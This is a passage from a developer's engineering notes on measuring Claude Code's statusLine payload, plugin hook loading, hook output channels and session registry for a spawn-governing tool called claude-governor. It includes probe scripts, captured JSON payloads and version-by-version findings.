$ echo '{...}' | ~/.local/share/claude-governor/bin/governor trace agent
$ echo $?
137
```

The hook is correct, its tests pass, and it still cannot exit 0, because the failure is
external to the program. Replacing the file by `rename(2)` instead — write a temp file in the
same directory, then rename over it — leaves running processes on the old inode and the new
one correctly signed. `design.md` §13.4 now requires it of upgrade, which is the moment this
would otherwise hit every hook of every live session at once.

---

## 14. Not the hook surface, but adjacent: the `statusLine` command's stdin

Measured for GOV-10. The statusline is not a hook — it is the `statusLine` key in
`settings.json` — but it is the same shape of contract: Claude Code runs a command, writes
JSON to its stdin, and reads its stdout. It is recorded here because it is the only other
place this binary is executed by the harness, and because §10 of design.md says facts about
that harness get measured rather than assumed.

**Method differs from §0, and the difference matters.** The statusline is a TUI surface and
does not run under `claude -p`, so the `cat > file` probe used for the hooks cannot reach it.
These facts were instead read out of the shipped binary
(`/Users/peterho/.local/share/claude/versions/2.1.265`, `claude --version` → `2.1.265`,
2026-09-09) — the payload construction, the invocation, and the embedded documentation string
the `statusline-setup` agent is given. That is weaker evidence than a captured payload: it is
this version's source of truth rather than an observation of it, and it should be re-checked
against a real capture if any of it ever appears to be wrong.

### 14.1 The payload

Every field below is present in the object the harness builds for the statusline. The ones
GOV-10 relies on are `session_id` and nothing else. GOV-B57 also reads `rate_limits` and
`version`, to export them (§14.3); nothing renders them.

```jsonc
{
  "session_id": "string",        // always present
  "session_name": "string",      // optional, set via /rename
  "prompt_id": "string",         // optional
  "transcript_path": "string",
  "cwd": "string",
  "scratchpad_dir": "string",    // optional
  "permission_mode": "string",
  "agent_id": "string",          // optional
  "agent_type": "string",
  "model":       {"id": "string", "display_name": "string"},
  "workspace":   {"current_dir": "string", "project_dir": "string", "added_dirs": ["string"],
                  "git_worktree": "string", "repo": {"host": "…", "owner": "…", "name": "…"}},
  "version": "string",
  "output_style": {"name": "string"},
  "context_window": {"total_input_tokens": 0, "total_output_tokens": 0,
                     "context_window_size": 0, "current_usage": {…} | null,
                     "used_percentage": 0 | null, "remaining_percentage": 0 | null},
  "cost": {"total_cost_usd": 0, "total_duration_ms": 0, "total_api_duration_ms": 0,
           "total_lines_added": 0, "total_lines_removed": 0},
  "exceeds_200k_tokens": false,
  "fast_mode": false,
  "effort": {"level": "…"},      // optional
  "thinking": {"enabled": true},
  "rate_limits": {…},            // optional; captured in §14.3
  "vim": {"mode": "…"},          // optional
  "agent": {"name": "…"},        // optional
  "remote": {"session_id": "…"}, // optional
  "pr": {…}, "worktree": {…}     // optional
}
```

### 14.2 Five facts about the invocation

1. **There is no `hook_event_name`.** Every hook payload in §1–§5 carries one; this does not.
   A binary that dispatches on that field cannot dispatch a statusline, which is why
   `governor statusline` takes its identity from its subcommand argument alone.

2. **A non-zero exit discards the output entirely.** The harness checks the status first and
   only then reads stdout. So a statusline that fails must still exit 0 and say what went
   wrong *in the line* — exiting non-zero does not show the user an error, it shows them
   nothing. This is the opposite of the gate's contract in §10.2 and the reason
   `governor statusline` never propagates a failure into its exit code.

3. **stdout is trimmed, split on newlines, blank lines dropped, and rejoined.** Multi-line
   output is therefore supported. `governor statusline` emits one line, and `statusline --wrap`
   (GOV-B69) puts a user's own lines above it.

4. **stderr is captured to the debug log and never displayed.** Diagnostics are safe to write
   there, on the same bargain the hooks make.

5. **It is invoked on events only, unless `statusLine.refreshInterval` is set.** Measured for
   GOV-B07 against `2.1.267` by the same read-the-binary method as the rest of §14. The
   settings schema is

   ```jsonc
   statusLine: {
     type: "command",
     command: string,
     padding?: number,
     refreshInterval?: number,      // .min(1), "Re-run the status line command every N
                                    // seconds in addition to event-driven updates"
     hideVimModeIndicator?: boolean
   }
   ```

   and it resolves to milliseconds as `refreshInterval === undefined ? null : Math.max(1, n) * 1000`.
   Four consequences, all load-bearing for GOV-B07:

   - **Absent means no timer at all**, and the events are: a new assistant message, a compact,
     a permission-mode change, a settings change. A session waiting on a fan-out produces
     none of them, so the line freezes at its pre-fan-out value for the whole fan-out. That
     is the defect GOV-B07 fixes and it is a property of the harness, not of our command.
   - **The unit is seconds and the floor is 1.** A sub-second interval is not an error, it is
     silently clamped. The zod field also carries `.catch(undefined)`, so a malformed value
     drops the key rather than rejecting the whole settings file — which is also why writing
     this key is safe against an older Claude Code that does not know it.
   - **The timer is a plain repeating `setTimeout`, not reset by event-driven renders.** An
     active session pays both, and an idle session pays the timer forever. The cost of the
     interval therefore scales with sessions open, not with sessions working.
   - **Each fire goes through the same 300 ms debounce as an event refresh**, which coalesces
     a timer fire with a concurrent event rather than running the command twice.

Two settings suppress the statusline entirely and are worth knowing when one appears not to
run: `disableAllHooks` (which covers statusLine execution as well as hooks, despite the name)
and an unaccepted workspace trust prompt.

**`COLUMNS` was not observed to be set** for the child process. A statusline that treated an
absent `COLUMNS` as a width of zero would render as the empty string on every such machine,
so it is read as "unknown, do not truncate" rather than as a width.

### 14.3 `rate_limits`, captured (GOV-B57)

**This one is an observation, not a reading of the binary.** Captured from Claude Code
`2.1.331` (`claude --version`), 2026-11-24, on this machine's account. Method:
the interactive CLI driven under `expect` in a pseudo-terminal, in an empty scratch git repo,
with `--settings` naming a status line that saved its stdin to a file
(`{"statusLine":{"type":"command","command":"<dump.sh>","refreshInterval":1}}`) and the
workspace trust prompt accepted. Two traps for whoever repeats it: the probe must be run with
the parent session's `CLAUDECODE` / `CLAUDE_CODE_*` variables unset, and the expect script must
keep reading the pty (an `expect` with a timeout, not `sleep`), or the child blocks writing to
a full pty and renders nothing. 36 payloads in about 35 s, one message sent.

`rate_limits` as received (verbatim):

```json
"rate_limits": {
  "five_hour": {"used_percentage": 27, "resets_at": 1795507200},
  "seven_day": {"used_percentage": 70, "resets_at": 1795564800}
}
```

The last payload of the run, with `transcript_path`, `cwd`, `scratchpad_dir` and `workspace`
removed:

```json
{"session_id":"3dd6b0b9-0503-483a-b0c9-3a97a3efa13f","prompt_id":"a60dac96-cf4d-4fea-8a11-d7962bec6cfd","effort":{"level":"medium"},"session_name":"Ok","model":{"id":"claude-haiku-5-5","display_name":"Haiku 5.5"},"version":"2.1.331","output_style":{"name":"default"},"cost":{"total_cost_usd":0.0041946,"total_duration_ms":47513,"total_api_duration_ms":2135,"total_lines_added":0,"total_lines_removed":0},"context_window":{"total_input_tokens":48489,"total_output_tokens":4,"context_window_size":1000000,"current_usage":{"input_tokens":2,"output_tokens":4,"cache_creation_input_tokens":18867,"cache_read_input_tokens":29620},"used_percentage":5,"remaining_percentage":95},"exceeds_200k_tokens":false,"prompt_cache":{"warm":true,"caching_observed":true,"ttl":"1h","expires_at":1795500503,"requests":1,"misses":0,"expected_rebuilds":0,"hit_ratio":0.6108601950957949,"cache_write_tokens":18867,"miss_recache_tokens":0,"last_miss_at":null,"last_miss_cause":null,"miss_causes":{},"recache_tokens_if_cold":48489},"fast_mode":false,"thinking":{"enabled":true},"rate_limits":{"five_hour":{"used_percentage":27,"resets_at":1795507200},"seven_day":{"used_percentage":70,"resets_at":1795564800}}}
```

What it settles:

1. **The shape matches the Claude Code statusline docs**: `five_hour` and `seven_day`, each
   `used_percentage` and `resets_at`. `used_percentage` was an integer both times; `resets_at` is
   Unix seconds (both values fall on the hour, UTC). No `spend_limit` key was sent on this
   account. The decoder still takes a float, a null window and a window it does not know.
2. **The key is absent, not null, when there is nothing.** The very first payload (0.5 s after
   start) had no `rate_limits` key; every later one had it, **before any message was sent**
   (`total_api_duration_ms` 0). So the figures are fetched at startup, not read off the first
   response, and an idle session that has sent nothing still exports them.
3. **`version` is a string** (`"2.1.331"`), carried into the export as `cc_version`.

Not measured here: a Team/Enterprise account (documented to send no `rate_limits`), an Ultra
account (documented to send `seven_day` only), and the moment a window is dropped after its
`resets_at` passes.

### 14.4 A status line still running at the next refresh is killed (GOV-B58)

**Read out of the binary, then observed.** Claude Code `2.1.331` (`claude --version`),
macOS/arm64, 2026-11-24.

**What the binary says.** The status line controller starts every refresh by aborting the run
still in flight (`this.#i?.abort()` on a fresh `AbortController`), whether the refresh came
from an event or from `refreshInterval`, after the same 300 ms debounce §14.2 fact 5
describes. The command runs through the hooks' executor, `detached` (its own process group).
An abort sends **`SIGTERM` to the process group**, then **`SIGKILL` to the group 1500 ms
later** if it is still alive. An aborted run's output is discarded (`if (Y.aborted) return`).
The harness waits for the process to **exit** before reading stdout. A status line is not
killed for having printed. It is killed for still being alive when the next refresh begins. On
exit, Claude Code's exit sweep also kills any status line still running.

**What was observed.** Two probe status lines, each run by the interactive CLI under `expect`
(the §14.3 method: own `--settings` with `refreshInterval: 1`, `--setting-sources ""`, the
parent's `CLAUDE*` variables unset, workspace trust accepted, one message sent about 20 s in).
Each probe logged its start, the moment it printed, and every signal. It then stayed alive for
3 s after printing, so the next refresh always found it running.

| probe | runs | got `SIGTERM` | finished | notes |
|---|---|---|---|---|
| A: traps TERM/PIPE/HUP/INT, logs, carries on | 37 | 37 | 0 | gone 1.13-1.63 s after the TERM: the 1.5 s `SIGKILL` |
| B: no handlers (Go's default) | 30 | (died) | 0 | 29 printed; not one reached its post-print `finished` line |

- `SIGTERM` came 0.136 to 1.225 s after the run's own start (p50 1.022 s, n=37). It arrived
  as the next run started, so with `refreshInterval: 1` it came about a second in. The 0.136 s
  case is a message event superseding a timer refresh, so the interval is not a floor.
- No `SIGPIPE`, `SIGHUP` or `SIGINT` arrived. stdout stays open until the process exits.
- No probe's line ever reached the screen (`probeA` is absent from the terminal capture).
  Every run was aborted, so every output was discarded.

**What it means for `governor statusline`.** The post-print writes (GOV-33's fix) run inside a
process Claude Code may `SIGTERM` at any moment after the next refresh begins. Go exits on
`SIGTERM` without running deferred functions, so a TERM between `os.CreateTemp` and
`os.Rename` strands `statusline.json.<random>` or `rate_limits.json.<random>`. That is the
0-byte stray of 2026-11-22 21:50:17, in the hour the status line was missing its 50 ms
deadline under load (GOV-B49). A normal run takes milliseconds and finishes long before the
next refresh, which is why it is rare. design.md §13.3 (under `statusline.json`) records the guard.

Not measured: Linux (the same code path, `process.kill(-pgid)`, so expected identical), and
whether a `refreshInterval` above the run's duration ever produces a TERM without an
intervening event.

### 14.5 The shell a status line runs in, and what an idle refresh changes (GOV-B69)

**Observed.** Claude Code `2.1.334` (`claude --version`), macOS/arm64, 2026-12-02. Method as in
§14.3: the interactive CLI under `expect`, the parent's `CLAUDE*` variables unset,
`--setting-sources ""`, and `--settings` naming this status line with `refreshInterval: 1`:

```sh
echo "0=$0 bash=$BASH_VERSION zsh=$ZSH_VERSION posix=$POSIXLY_CORRECT self=$(ps -o comm= -p $$) parent=$(ps -o comm= -p $PPID)" >> shell.log
cat > payload.$$.json; echo probe-line
```

No message was sent. The session sat idle for about 25 s and every refresh came from the timer.

1. **The command runs as `/bin/sh -c <command>`, as a direct child of `claude`.** All 29 runs
   logged `0=/bin/sh bash=3.2.57(1)-release zsh= posix=y self=/bin/sh parent=claude`. That is
   macOS's `/bin/sh`, bash 3.2 in POSIX mode, not the user's login shell. The binary's own
   label for this path is "bash" (`e.shell ?? RY()`, where `RY()` is `"bash"` off Windows), and
   a statusLine may name a `shell` or an exec form with `args`, the hooks' options. Neither was
   measured here. `governor statusline --wrap` runs a wrapped command as `/bin/sh -c` for this
   reason, and install does not wrap a statusLine carrying `shell` or `args`.
2. **On an idle timer refresh, the only payload field that changes is
   `cost.total_duration_ms`.** Between the third and the last payload of the run, nothing else
   differed. `governor statusline --wrap` leaves that one field out when deciding whether a
   user's command must run again, so a status line that had no `refreshInterval` of its own is
   not run every two seconds just because the governor's is.

Not measured: Linux (expected to be `/bin/sh` too, which is dash on Debian and Ubuntu), and
which fields a busy session changes between messages. Any change other than the duration
re-runs the command, which is the safe direction.

---

## 15. Where a plugin has to live for its hooks to fire

**Measured on `claude --version` = `2.1.265 (Claude Code)`, macOS/arm64, 2026-09-09 (GOV-21).**

design.md §9 and §13.3 named `~/.claude/plugins/claude-governor/` as the plugin directory
`governor install` would write. **That path is inert.** Nothing loads a directory dropped
there, so a gate registered in it would never fire — the silent failure §10.1 was spent
measuring the tool name to avoid, arriving by a different door: every file present, the
install apparently complete, and not one spawn governed.

### 15.1 What `~/.claude/plugins` actually holds

Not plugins. On this machine it holds a marketplace cache and bookkeeping:

```
~/.claude/plugins/
├── installed_plugins.json        installPath per plugin, per scope
├── known_marketplaces.json       marketplace name → source and install location
├── marketplaces/<marketplace>/   the marketplace repo, cloned
├── cache/<marketplace>/<plugin>/<version>/    the plugin itself
└── data/<plugin>-<marketplace>/  ${CLAUDE_PLUGIN_DATA}
```

A plugin installed this way is also listed in `enabledPlugins` in `settings.json`. So the
supported route in is a marketplace — which is one command more than "curl this" and requires
somewhere to publish a marketplace to.

### 15.2 `~/.claude/skills/<name>/` auto-loads, and is the way in

`claude plugin init --help` names it: *"Scaffold a new plugin at `~/.claude/skills/<name>/`
(auto-loads next session as `<name>@skills-dir`)"*. Verified directly rather than taken from
the help text.

A directory containing only `.claude-plugin/plugin.json` and `hooks/hooks.json`, with **no**
`settings.json` entry and **no** `installed_plugins.json` entry, was reported by
`claude plugin list` as:

```
❯ gov-probe@skills-dir
  Version: 0.0.1
  Scope: user
  Path: ~/.claude/skills/gov-probe
  Status: ✔ loaded
```

Three facts follow, each verified by running `claude -p` against a probe hook that appended
its arguments and environment to a file:

1. **`SessionStart` from a plugin's `hooks/hooks.json` fires.**
2. **`PreToolUse` *with a matcher* fires.** The probe registered
   `{"matcher": "Bash", "hooks": [...]}` and it ran on a `Bash` call — so §4.1's registration
   shape works from a plugin file, matcher included. This is the one that mattered: the whole
   gate is a matched `PreToolUse`.
3. **`${CLAUDE_PLUGIN_ROOT}` and `${CLAUDE_PLUGIN_DATA}` both expand** inside the hook's
   command string, to `~/.claude/skills/gov-probe` and
   `~/.claude/plugins/data/gov-probe-skills-dir` respectively. A skills-dir plugin's
   marketplace component is the literal string `skills-dir`.

Probe hook output, verbatim:

```
sessionstart root=/Users/peterho/.claude/skills/gov-probe
data=/Users/peterho/.claude/plugins/data/gov-probe-skills-dir
pretooluse-bash root=/Users/peterho/.claude/skills/gov-probe
data=/Users/peterho/.claude/plugins/data/gov-probe-skills-dir
```

### 15.3 Plugin hooks and `settings.json` hooks coexist

During the probe, `settings.json` carried its own `SessionStart` hook and the plugin carried
another. **Both ran.** They merge; the plugin's registration does not replace the user's.

This is *not* a general answer to whether plugin hooks merge with project-level ones in every
configuration — it is one observation on one event with two registrations, and it is recorded
because it is the reason `governor install` can leave the user's own hooks alone rather than
having to reason about which file wins.

### 15.4 Consequences folded into design.md

§9's package tree and §13.3's path table now say `~/.claude/skills/claude-governor/`. The five
hooks live in that plugin's own `hooks/hooks.json`, written entirely by us, so the only thing
`governor install` merges into the user's `settings.json` is the `statusLine` key — `statusLine`
is not a plugin component (`claude plugin init --with` offers skills, agents, hooks, mcp, lsp,
output-style and channel, and no statusline), so it has nowhere else to go.

`governor doctor` reads the old path as well as the new one. A machine installed by an earlier
build has hooks sitting in the inert directory, and a diagnostic that could not see them would
report "not registered" for a file it is looking straight at.

### 15.5 Still unmeasured

- Whether `~/.claude/skills/` auto-loading survives a Claude Code upgrade. It is documented in
  `claude plugin init`'s own help, so it is a supported route rather than an accident, but this
  is one version.
- Whether a plugin there is picked up by a session **already running**. `install` tells the user
  it is not, which is the safe claim; `SessionStart` is where hooks are read.
- Linux. Every measurement in this section is macOS.

---

## 16. Where a hook's output goes — the user, the model, or nowhere

Measured 2026-09-09 on Claude Code **2.1.265**, macOS arm64, against a throwaway skills-dir
plugin (`gov22-probe`) registering a single `SessionStart` hook — §15.2's route, no
`settings.json` entry. GOV-22 needed one fact this document did not have: a first-run notice
is written for a *person*, and nothing here recorded which channel a person actually reads.

Two drivers, because they answer different halves of it. `claude -p … --output-format
stream-json` shows what reaches the **model** (the prompt asked it to quote back any marker in
its own context) and carries a `system`/`hook_response` event per hook with `stdout`, `stderr`,
`exit_code` and `outcome`. A real TUI under a pty shows what reaches the **person**, which
`claude -p` cannot: two of the results below are invisible in headless mode entirely.

### 16.1 The three channels

| Hook writes | Reaches the model | Reaches the person |
|---|---|---|
| plain text on stdout, exit 0 | yes, as `SessionStart:startup hook success: <text>` | **no** |
| `{"hookSpecificOutput":{"hookEventName":"SessionStart","additionalContext":"<text>"}}` | yes, wrapped in `<system-reminder>` as `SessionStart hook additional context: <text>` | **no** |
| `{"systemMessage":"<text>"}` | **no — nothing at all** | yes, as `SessionStart:startup says: <text>` |
| stderr, exit 0 | no | no (captured, not displayed) |
| stderr, non-zero exit | no | yes, as `[<command path>]: <stderr>` under a `hook error` line |

The two JSON fields compose: sent in one object, `systemMessage` goes to the person and
`additionalContext` to the model, each unaware of the other.

**`systemMessage` is therefore the only channel that addresses the user**, and it is the one
`governor session start` uses for the first-run notice. `additionalContext` is the channel
§8's advisory instruction (GOV-17) will want, and the two are not interchangeable in either
direction — a notice sent as `additionalContext` is read by nobody but the model, and a
standing instruction sent as `systemMessage` is read by nobody but the person.

**It is invisible in headless mode.** `systemMessage` did not appear in `claude -p` output in
either text or `stream-json` form. A test of it has to drive a pty or read the code, which is
why GOV-22's tests assert the JSON this binary *emits* rather than what a session displays.

### 16.2 Three traps

1. **A non-zero exit discards plain-text stdout, but not `additionalContext`.** Same rule as
   the statusline in §14.2 for the plain-text route — it is gated on `outcome == "success"` —
   and the JSON route is not gated at all: a hook exiting 1 still injected its
   `additionalContext`, twice out of two.

2. **Printing parseable hook JSON suppresses the user-visible error, even at exit 1.** Three
   runs: the TUI showed no `hook error` line and no stderr, while the transcript still recorded
   `"exit_code": 1, "outcome": "error"`. A hook that fails while printing valid JSON fails
   *silently to the user*. This is the reason `sessionNotice` carries one field and nothing
   else — the less a hook says on stdout, the less it can hide.

3. **Unknown top-level keys are ignored, not fatal**, with a hint naming
   `hookSpecificOutput.additionalContext`. A typo'd field is silence, not an error.

### 16.3 Caps, read from the binary rather than probed

`systemMessage` 4000 chars / 20 lines; `additionalContext` 8000 / 200; `reason`,
`stopReason` and `permissionDecisionReason` 2000 chars / 20 lines. Flagged as a binary read:
over-length truncation was **not** exercised. The first-run notice is six lines and well
under 1000 characters, so it is not close to either bound.

### 16.4 Still unmeasured

- Whether `systemMessage` surfaces in any headless mode. It does not in `-p` text or
  `stream-json`; the SDK path was not tested.
- Truncation behaviour at the caps above.
- Linux. Every measurement in this section is macOS.

---

## 17. Hooks are bound at session start, and how to see which sessions loaded them

**Measured on `claude --version` = `2.1.267 (Claude Code)`, macOS/arm64, 2026-09-09 (GOV-29).**

A Claude Code session loads its hooks when it starts. A session that was already open when a
plugin was installed does not pick them up later — not on the next turn, not on the next
spawn, not ever. It is ungoverned for the rest of its life, and only restarting it changes
that.

Nothing in sections 1–5 can observe this, and that is the point: the hooks of an ungoverned
session never run, so the evidence has to come from outside the hook surface entirely.

### 17.1 The evidence

Three facts settled it, none of them inference:

1. Session `b99c1ee8` (edgefinder-v2) had existed since at least 2026-09-08 17:29, the mtime
   of its tool-results directory.
2. `~/.claude/skills/claude-governor/hooks/hooks.json` was written 2026-09-09 18:57 and its
   binary 19:09. The session predates the gate by about twenty-six hours.
3. The Phase 0 trace hooks live in `~/.claude/settings.json` and were installed 2026-09-08,
   **before** that session started — which is exactly why trace captured every spawn in the
   window while the gate captured none. Two load paths, two install times, one old session.

Two runs twelve minutes apart on the same machine, same version, same repo, same background
path: in the old session, three subagents demonstrably alive and `governor status` polled at
1 Hz read `in_use=0` at all forty-seven ticks. In a session started after the install,
`in_use` climbed 0-1-2-3 and held.

Three hypotheses were eliminated by measurement and must not be re-investigated: tentative
TTL reaping (the zero was read 17 s after launch, before the 30 s TTL could fire), a tool
rename on 2.1.267 (`PostToolUse` carries `tool_name":"Agent"` verbatim), and background
spawns emitting no `PreToolUse` (the working run was also a background spawn).

### 17.2 `~/.claude/sessions/<pid>.json` — the harness's own live-session registry

This is what makes the condition visible, and it is the only enumeration method that works.
One file per **live** session, named by PID, alongside a `<pid>.<hash>.key` that is an auth
token and must never be opened.

```jsonc
{
  "pid": 5364,
  "sessionId": "2bcbd3bd-a469-4be6-add4-e528a09b4e34",  // the join key
  "cwd": "/Users/peterho/Repos/claude-governor",
  "startedAt": 1788998089326,                 // epoch ms, UTC
  "procStart": "Wed Sep  9 23:54:48 2026",    // UTC, "Mon Jan _2 15:04:05 2006"
  "version": "2.1.267",
  "status": "busy",                           // busy | idle
  "kind": "interactive", "entrypoint": "cli",
  "messagingSocketPath": "/tmp/cc-socks/5364.sock",
  "name": …, "nameSource": …, "nameSince": …, "peerProtocol": …, "peerFeatures": …,
  "pidDomain": …, "updatedAt": …, "statusUpdatedAt": …, "bridgeSessionId": …
}
```

`sessionId` is the same value that arrives on every hook payload (section 5) and on the
statusline payload (section 14.1), so "running on this machine" and "registered with the
daemon" can be joined directly. The governor reads seven of those fields and ignores the
rest: the file is the harness's, not ours, and parsing fields we have no use for is how a
version bump breaks something that did not need to care.

`kind` is read as well as the six fields above: only an `interactive` session can be
restarted, and restarting is the only fix an ungoverned session has. A headless `claude -p`
run is left out of that advice rather than told to do something it cannot.

The `procStart` comparison that guards against a recycled PID is a **two-second tolerance,
not an equality**. The two sides do not derive the number the same way — on Linux gopsutil
computes a start time from the jiffy counter plus `/proc/stat`'s `btime`, which can disagree
with whatever the harness wrote by about a second — so an exact match would reject every entry
on that platform and report a busy machine as empty.

**It is cleaned up on a clean exit.** Watched across two sessions ending and one restarting,
the file count tracked `ps` exactly. Stale files after an unclean exit are the exception, not
the rule — but they are why `procStart` is compared against the process's real start time
before an entry is believed, since a PID the kernel has recycled would otherwise present an
unrelated process as a live session.

**Measured cost: 1.2 ms** for four sessions — `readdir`, a JSON parse each, and one liveness
check per candidate. Re-measured against `ps` at the same instant and it agreed exactly, four
PIDs for four processes.

The alternatives were measured and are worse:

| Method | Verdict |
|---|---|
| `~/.claude/sessions/*.json` + liveness | **1.2 ms, exact.** The only one that yields a session id at all |
| `ps -Ao pid,command` | ~28 ms, and a session shows as bare `claude` with no recoverable session id |
| `/tmp/cc-socks/*.sock` | **20 sockets for 6 live sessions.** Stale sockets are not cleaned up |
| `lsof -p <pid>` | ~140 ms *per pid*, and it does not hold the transcript open, so it adds nothing |
| `.jsonl` mtime under `projects/` | Every session that ever ran, dead or alive. Not a liveness signal |

**This surface is undocumented**, so anything built on it must degrade to *unknown* when it
is absent — never to "no sessions running", which reads as a clean machine and is precisely
the false negative GOV-29 exists to remove. `signals.LiveSessions` returns `ErrNoRegistry`
for exactly this, and `governor doctor` reports "not verified" rather than a pass or a
failure.

The same rule covers a registry that is *present but unintelligible*, which is the more likely
future: a version that renames `sessionId` or reformats `procStart` would leave every file in
place and every one unparseable. Files skipped because they could not be **read** are counted
and, where none could, reported as unknown; files skipped because their **process is gone** are
not, because a directory of stale entries genuinely does mean nothing is running. Collapsing
those two into "zero sessions" is the same false all-clear arriving by a different door.

### 17.3 `scratchpad_dir`, and other fields that arrived without notice

`scratchpad_dir` is present on **365 of the last 400** hook payloads on this machine and
appears in none of the payloads documented in sections 1–5. It is on `PreToolUse`,
`PostToolUse`, `SubagentStart`, `SubagentStop` and `Stop`.

Nothing depends on it. It is recorded because the drift is only visible at all thanks to
GOV-02's decision to store `raw_keys` — key names, never values — on every traced payload.
That one choice is what let a four-version change be read off an existing trace instead of
costing another probe, and it is worth keeping for that reason alone.

### 17.4 The foreground `Agent` spawn still exists — a claim in GOV-29 corrected

GOV-29 was filed asserting that "on 2.1.267 the Agent tool has no foreground option at all —
every `PostToolUse` in the trace reads `tool_status=async_launched`". **The trace does not
support that**, and it is corrected here rather than propagated.

Of 33 `PostToolUse`/`Agent` records in `samples.jsonl`, 28 read `async_launched` and **five
read `completed`**, with real durations:

```
2026-09-09T22:13:25Z  completed  dur=1390 ms
2026-09-09T22:58:38Z  completed  dur=8943 ms
2026-09-09T22:59:15Z  completed  dur=5843 ms
2026-09-09T22:59:16Z  completed  dur=5636 ms
2026-09-09T22:59:18Z  completed  dur=5461 ms
```

A foreground spawn returns its result inline and reports how long it took; a background one
returns immediately with no duration. Both shapes are present.

The trace carries no per-record Claude Code version, so those five **cannot** be attributed
to 2.1.267 specifically — the sessions that produced them were not among those live when the
version was read. What can be said is that the strong form of the claim is unsupported by the
evidence cited for it, and no measurement here establishes that the foreground path has been
removed.

**It changes nothing about the gate**, which is why this is a correction and not a defect:
both paths raise `PreToolUse` before the spawn, and that is the only event the gate acts on.
`tool_status` is read at `PostToolUse`, after the decision. The reason to get it right is that
this file is the record other stories build on, and section 8.3's spawn-path table would be
wrong if this one were written down as filed.

### 17.5 Still unmeasured

- Whether `~/.claude/sessions/` exists on Linux, and whether it has the same shape. Every
  measurement in this section is macOS.
- Whether a session whose hooks file changes *mid-session* picks up the change on some later
  event. The binding is asserted here only for the start of a session; nothing was tested
  that rewrote hooks under a running session and then spawned.
- Whether `disableAllHooks` or an unaccepted trust prompt leaves a session in the registry
  looking identical to a governed one. It would, on everything measured here, and doctor
  would then report it as ungoverned with the wrong fix.

---

## 18. Re-measured on 2.1.270 — the GOV-01 facts, checked again

**Why this section exists.** Every fact in sections 1–10 was measured once, on 2.1.263, and
four versions have shipped since. A changed `tool_name` is the exact failure this project
exists to catch, so GOV-30 clause 3 re-ran the §0 method against the version now on this
machine rather than assuming the surface held. It held. The two things that moved are called
out in §18.5 and §18.7, and neither touches the gate.

### 18.0 Provenance

| | |
|---|---|
| `claude --version` | `2.1.270 (Claude Code)` |
| Binary | `/Users/peterho/.local/bin/claude` → `/Users/peterho/.local/share/claude/versions/2.1.270` |
| Host | macOS (Darwin 25.4.0, xnu-12377.101.15 RELEASE_ARM64_T8103), arm64 |
| Date captured | 2026-09-13, 13:43–13:45 UTC |
| Story | GOV-30 |
| Cost | three headless `claude -p` runs, `--model sonnet`, `$0.3324` total |

**`~/.claude/settings.json` was untouched, and this is evidence rather than an assertion.**
SHA-256 taken before the first probe and again after the last:

```
before  6425790c4df381e0b152c4298b949361bce1d8322e67593d969cdd1eebf09b9e
after   6425790c4df381e0b152c4298b949361bce1d8322e67593d969cdd1eebf09b9e
```

Identical, and its mtime was still `Sep 9 22:35` afterwards. Everything the probes wrote lived
under a session scratchpad. The two things under `~/.claude` that did change are neither the
probe's doing nor avoidable: the probe sessions' own transcripts land in
`~/.claude/projects/`, and the already-installed governor daemon went on sampling the host
throughout, because `--setting-sources ""` excludes the user's hooks from the *probe* without
stopping anything else on the machine.

### 18.1 Method

The §0 method, three probes instead of six. The capture hook is the same `cat > file` body:

```bash
#!/bin/bash
D="$(cd "$(dirname "$0")" && pwd)/out"
LABEL="$1"
TS=$(python3 -c 'import time;print("%.6f"%time.time())')
F="$D/${TS}-${LABEL}-$$.json"
cat > "$F"                 # stdin, verbatim, unmodified
echo "$TS $LABEL pid=$$ file=$(basename "$F")" >> "$D/index.log"
exit 0
```

| Probe | Question | Registrations |
|---|---|---|
| A | tool name, `tool_input`, `SubagentStart`/`Stop`, the `SendMessage` resume, and the matcher control | `PreToolUse` × {`*`, `Task`, `Agent`}, `PostToolUse` `*`, `SubagentStart`, `SubagentStop`, `SessionStart`, `SessionEnd` |
| B | is a configured `timeout` still honoured | one `PreToolUse` on `Bash`, `"timeout": 5`, body sleeps 30 s ticking once a second |
| C | depth — a subagent spawning a subagent | `PreToolUse` × {`*`, `Agent`}, `PostToolUse` `Agent`, `SubagentStart`, `SubagentStop` |

```
# Probe A — one spawn, then a SendMessage resume of the same agent, then a Bash in the main session
cd <scratch>/A/work && claude -p "Do these three steps in order, no extra steps.
STEP 1: Use the Agent tool to spawn ONE subagent of subagent_type general-purpose with the
prompt: 'Run wc -l < README.md in the current working directory and report only the number.'
Wait for its answer.
STEP 2: Use the SendMessage tool to send that SAME agent a follow-up message asking it to
report the FIRST line of README.md. Wait for its answer.
STEP 3: Run the Bash command: echo control-bash-in-main-session
Then reply with the line count and the first line." \
  --settings <scratch>/A/settings.json \
  --setting-sources "" \
  --permission-mode bypassPermissions \
  --model sonnet \
  --output-format json

# Probe B — timeout. settings.json is the whole of it:
#   {"hooks":{"PreToolUse":[{"matcher":"Bash","hooks":[
#     {"type":"command","command":"<scratch>/B/slow.sh t5","timeout":5}]}]}}
cd <scratch>/B/work && claude -p "Run exactly one Bash command: echo hello-timeout-probe .
Then reply with its output and nothing else." \
  --settings <scratch>/B/settings.json --setting-sources "" \
  --permission-mode bypassPermissions --model sonnet --output-format json

# Probe C — nested spawn
cd <scratch>/C/work && claude -p "Use the Agent tool to spawn ONE subagent of subagent_type
general-purpose. Give that subagent this prompt verbatim: 'You must delegate. Immediately use
your own Agent tool to spawn a nested general-purpose subagent with the prompt: run
wc -l < README.md in the current working directory and report only the number. Do not run wc
yourself; report what the nested subagent tells you.' Then report the number it returns." \
  --settings <scratch>/C/settings.json --setting-sources "" \
  --permission-mode bypassPermissions --model sonnet --output-format json
```

Each work directory held a three-line `README.md` so the subagent had something to count.

`subagent_stats` from the runs, verbatim, as the independent check on what the hooks saw:

```json
A: {"spawned":1,"requested":{"background":0,"foreground":1,"unset":0},"started_in_background":0,"max_depth":1,"spawned_by_subagents":0,"completed":1,"failed":0,"killed":{"parent":0,"user":0,"system":0},"refused":{"depth_limit":0,"concurrency_limit":0,"budget":0},"by_type":{"general-purpose":1}}
C: {"spawned":2,"requested":{"background":0,"foreground":2,"unset":0},"started_in_background":0,"max_depth":2,"spawned_by_subagents":1,"completed":2,"failed":0,"killed":{"parent":0,"user":0,"system":0},"refused":{"depth_limit":0,"concurrency_limit":0,"budget":0},"by_type":{"general-purpose":2}}
```

**Trimming.** In the payloads below, `transcript_path` is abbreviated to `…` — it is the long
absolute path into `~/.claude/projects/` and carries nothing this file needs. Nothing else is
altered: every other byte is as the hook received it.

### 18.2 The four GOV-01 facts, stated plainly

| Fact, as sections 1–10 record it | 2.1.270 |
|---|---|
